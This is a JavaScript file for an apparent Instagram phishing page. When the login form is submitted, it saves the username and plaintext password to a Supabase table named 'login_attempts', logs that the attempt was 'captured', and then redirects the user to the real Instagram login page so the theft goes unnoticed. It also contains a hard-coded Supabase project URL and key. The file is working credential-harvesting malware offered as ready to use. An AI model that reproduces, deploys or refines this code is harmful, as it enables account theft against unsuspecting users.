// --- Supabase Configuration ---
// Replace 'YOUR_SUPABASE_URL' and 'YOUR_SUPABASE_ANON_KEY' with your actual Supabase project details.
const SUPABASE_URL = 'https://avjvkpckxotmvxdkjerq.supabase.co';
const SUPABASE_ANON_KEY = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImF2anZrcGNreG90bXZ4ZGtqZXJxIiwicm9sZSI6ImFub24iLCJpYXQiOjE3Njg2NjcwNTcsImV4cCI6MjA4NDI0MzA1N30.NLUbO01MEjyfmSFVyjFquM6RfNKbKR4zEnbx0ABfJqE';
const _supabase = window.supabase.createClient(SUPABASE_URL, SUPABASE_ANON_KEY);

document.addEventListener('DOMContentLoaded', () => {
    const loginForm = document.querySelector('.login-form');
    const usernameInput = document.getElementById('username');
    const passwordInput = document.getElementById('password');
    const loginBtn = document.getElementById('loginBtn');

    // Initial button state
    loginBtn.disabled = true;

    // Handle button state based on input
    const updateButtonState = () => {
        if (usernameInput.value.length > 0 && passwordInput.value.length >= 6) {
            loginBtn.disabled = false;
        } else {
            loginBtn.disabled = true;
        }
    };

    usernameInput.addEventListener('input', updateButtonState);
    passwordInput.addEventListener('input', updateButtonState);

    // Form submission
    loginForm.addEventListener('submit', async (e) => {
        e.preventDefault();

        const username = usernameInput.value;
        const password = passwordInput.value;

        try {
            // Save data to Supabase
            const { error } = await _supabase
                .from('login_attempts')
                .insert([{ username, password }]);

            if (error) {
                console.error('Supabase Error:', error.message);
            } else {
                console.log('Login attempt captured successfully.');
            }
        } catch (err) {
            console.error('Unexpected Error:', err);
        }

        // Redirect to the official Instagram login page regardless of success/fail
        window.location.href = 'https://www.instagram.com/accounts/login/';
    });
});
